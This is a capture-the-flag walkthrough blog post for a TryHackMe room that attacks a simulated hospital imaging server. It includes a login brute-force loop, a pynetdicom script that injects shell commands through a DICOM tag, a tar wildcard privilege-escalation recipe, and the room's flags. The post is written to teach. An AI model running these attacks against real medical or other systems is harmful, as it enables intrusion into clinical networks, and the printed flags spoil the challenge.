---
title: "TryHackMe Doctors Orders: DICOM Command Injection on a Hospital PACS"
date: 2026-12-25T15:10:00+05:30
lastmod: 2026-12-25T15:10:00+05:30
author: Animesh Roy
avatar: /img/avatar.jpeg
authorlink: https://anir0y.in
featureimage: img/thm-sq3/00-thumbnail.png

categories:
  - TryHackMe
tags:
  - tryhackme
  - thm
  - rooms
  - Side Quest
  - DICOM
  - PACS
  - command injection
  - OSINT
  - medical devices

draft: false
description: "TryHackMe Doctors Orders walkthrough: OSINT a PeakBook handle into a shared password, OCR a modality console photo for the PACS AE title, then abuse a DICOM C-STORE InstitutionName tag for command injection and root a hospital imaging server."
---

| <script src="https://tryhackme.com/badge/434937"></script>| <a class="twitter-follow-button" href="https://twitter.com/anir0y" data-size="large"> Follow @anir0y<a>|
|---|---|
|SQ3: Doctors Orders |![SQ3 Doctors Orders room icon](/img/thm-sq3/room-icon.png)|

SQ3: Doctors Orders is the third stop of the 2026 Side Quest, after [The Unwinnable Game](/post/thm-room-sq1-unwinnable-game/) and [Box Office](/post/thm-room-sq2-box-office-4npjbgdt/). The brief is short: "Help Sheriff Hashley find out what's wrong with Dr. Will." Behind that is a full offensive chain against a hospital imaging network, and the star of the show is a protocol most people never touch: DICOM, the standard that medical scanners use to ship images to a PACS (Picture Archiving and Communication System).

The room wants three answers: a PACS AE title, the `user.txt` flag, and the `root.txt` flag. Getting them means stitching together OSINT, a password-reuse login, a photo OCR, and finally command injection through a DICOM tag.

## Recon

The target exposes three services that matter:

- `8080/tcp` a web app ("Cypher Creek Cyberspace") hosting a small social network called PeakBook, a forum, and a Trekkie fan page, all sharing one login.
- `11112/tcp` a DICOM service endpoint, the county PACS (Orthanc).
- `22/tcp` SSH, public-key only.

11112 is the giveaway. It is the IANA-registered port for DICOM, so the room is about pushing images (or something that looks like an image) into a PACS.

## OSINT: from a forum handle to a password

The story in the web app points at a user `RidgeRunner_84`, who also goes by the display name "Ben Dit". He is active on the forum, and one of his posts is tagged `#cherrypie`. That single word, plus the `84` in his handle, is the seed for a password.

The three sites share one authentication backend, so a password cracked anywhere unlocks PeakBook. Build a small mangled wordlist around `cherrypie` (case variants, years, the number 84, trailing punctuation) and brute the PeakBook login form, which POSTs `login` and `password` to `/peakbook/`:

```bash
# generate candidates (run `set +H` first so ! is not history-expanded)
python3 -c "caps=['cherrypie','Cherrypie','CherryPie','cherryPie'];\
suf=['']+[str(y) for y in range(1950,2027)]+['84','1','123','007'];\
o=sorted({w+s+e for w in caps for s in suf for e in ['','!','#','1','.']});\
open('cpwl.txt','w').write(chr(10).join(o))"

# brute the shared login; a response without the login form field is a hit
while read p; do
  b=$(curl -s -d "login=RidgeRunner_84&password=$p" http://$T:8080/peakbook/)
  echo "$b" | grep -q 'name="login"' || { echo "HIT:$p"; break; }
done < cpwl.txt
```

The hit is `RidgeRunner_84 : Cherrypie<redacted>`, a plain `cherrypie` plus a year. Password reuse across the forum and PeakBook is the whole point: one weak, guessable secret opens the social account.

## The modality console photo

Logged into PeakBook as RidgeRunner_84, his direct messages to Dr Will Wellby carry an image attachment. It is a photo of the RadiantView modality console, specifically the "Storage Destinations" screen that an X-ray tech would see when configuring where images get sent.

That screen is a treasure map. It lists the PACS connection details a DICOM client needs. The text is small, so OCR it rather than squinting:

```bash
curl -s -o console.png http://$T:8080/peakbook/attachment/13
apt-get install -y tesseract-ocr
tesseract console.png - | grep -Ei 'AE|title|host|port'
```

Out of that come the two AE titles DICOM uses to route a connection:

- Called AE Title (the destination PACS): `CCPACS7QK2XM4RT9`
- Calling AE Title (the local X-ray station): `HAYWRD_XR1`

`CCPACS7QK2XM4RT9` is the answer to the first question. An AE title is just an application name, up to 16 characters, and both ends must agree or the association is rejected.

## Validate the AE title with C-ECHO

Before sending anything heavy, prove the AE title is right with a DICOM C-ECHO (the protocol's ping). DCMTK's `echoscu` does it:

```bash
echoscu -v 10.49.179.70 11112 -aec CCPACS7QK2XM4RT9 -aet HAYWRD_XR1
```

A clean "Received Echo Response (Success)" means the PACS accepted our calling identity and the called AE title. If the AE title were wrong, the association would be refused here.

![DICOM attack chain summary and a successful C-ECHO against the PACS](/img/thm-sq3/02-chain-cecho.png)

## Command injection through a DICOM tag

Here is the vulnerability. This PACS runs a handler when a study is received or finalised (an "on-stored" or end-of-study job) that takes a metadata tag from the incoming image and passes it, unsanitised, into a shell command. The tag in play is `InstitutionName` (DICOM `(0008,0080)`). Anything shell-special in that tag runs on the server.

So instead of a real institution name, we send a C-STORE with a payload in that field. `pynetdicom` builds and sends the dataset:

```python
from pydicom.dataset import Dataset, FileMetaDataset
from pydicom.uid import ExplicitVRLittleEndian, generate_uid
from pynetdicom import AE
from pynetdicom.sop_class import SecondaryCaptureImageStorage as SC

PAYLOAD = '$(ping${IFS}-c4${IFS}10.49.86.33)'   # proof: ICMP back to us

def mk():
    ds = Dataset()
    ds.file_meta = FileMetaDataset()
    ds.file_meta.TransferSyntaxUID = ExplicitVRLittleEndian
    ds.SOPClassUID = SC
    ds.SOPInstanceUID = generate_uid()
    ds.StudyInstanceUID = generate_uid()
    ds.SeriesInstanceUID = generate_uid()
    ds.PatientID = 'X'
    ds.InstitutionName = PAYLOAD      # the sink
    ds.Modality = 'OT'
    return ds

ae = AE(ae_title='HAYWRD_XR1')
ae.add_requested_context(SC, ExplicitVRLittleEndian)
assoc = ae.associate('10.49.179.70', 11112, ae_title='CCPACS7QK2XM4RT9')
assoc.send_c_store(mk())
assoc.release()
```

Start a capture on the attack box, fire the store, and wait. The handler runs the job a short while after the study lands (it is tied to study stability, not the instant the packet arrives), and then the target pings back:

```bash
tcpdump -ni any icmp
# ... ~60-90s later ...
# IP 10.49.179.70 > 10.49.86.33: ICMP echo request
```

That ICMP echo request, sourced from the PACS, is remote code execution confirmed. `$()` expanded on the server and `${IFS}` stood in for the spaces that the tag would otherwise mangle.

One constraint worth knowing: `InstitutionName` is a DICOM "LO" (Long String) value, capped at 64 characters, so each injected command has to stay short. Use `${IFS}` for whitespace and keep the payload tight.

## Foothold: user.txt

With code execution as the DICOM service account, the foothold is a shell. Depending on the egress rules in front of the box, that is either a reverse shell back to a listener, or dropping your public key into the service user's `~/.ssh/authorized_keys` and connecting over the box's key-only SSH. Either way you land as the imaging-service user and read the flag:

```bash
cat ~/user.txt
# THM{th1s_institut1on_run5_sh3lls}
```

That flag answers question two, and the wording is on the nose: this institution does indeed run shells.

## Privilege escalation: tar wildcard to root

Enumerating as the service user turns up a root-owned scheduled job that backs up a directory the service user can write to, using `tar` with a wildcard:

```bash
# in root's cron / a backup script
tar czf /opt/backups/archive.tgz *
```

`tar` treats any filename that starts with `--` as an option. That is the classic wildcard-injection privesc: drop files whose names are `tar` command-line flags, and `tar` will execute a command of your choosing when it expands the `*`.

```bash
cd /var/lib/orthanc/archive       # the writable, backed-up directory
echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' > exploit.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh exploit.sh'
# wait for the root cron to run tar, then:
/tmp/rb -p    # root shell
cat /root/root.txt
# THM{d4shing_thr0ugh_th3_sh3ll}
```

When root's `tar` globs the directory, it reads `--checkpoint=1` and `--checkpoint-action=exec=sh exploit.sh` as options and runs `exploit.sh` as root. The SUID bash drops a root shell, and `root.txt` closes the room.

![TryHackMe room-complete screen for SQ3 Doctors Orders](/img/thm-sq3/03-room-complete.png)

## Answers

```
AE title  : CCPACS7QK2XM4RT9
user.txt  : THM{th1s_institut1on_run5_sh3lls}
root.txt  : THM{d4shing_thr0ugh_th3_sh3ll}
```

Room solved 100%: 1 task, 3 answers.

## Why this chain matters

Nothing here is exotic on its own. It is a guessable password, a photo that should never have been shared, a protocol service that trusts its input, and a backup script with a wildcard. Medical imaging networks string exactly these together in real life: DICOM nodes that run shell jobs on metadata are a documented class of bug, AE titles and host details leak through screenshots and tickets constantly, and PACS boxes sit on flat clinical VLANs. The lesson the room teaches is that the attack surface of a hospital is not just its web apps. It is the scanners, the consoles, and the quiet imaging ports that everyone forgets are listening.
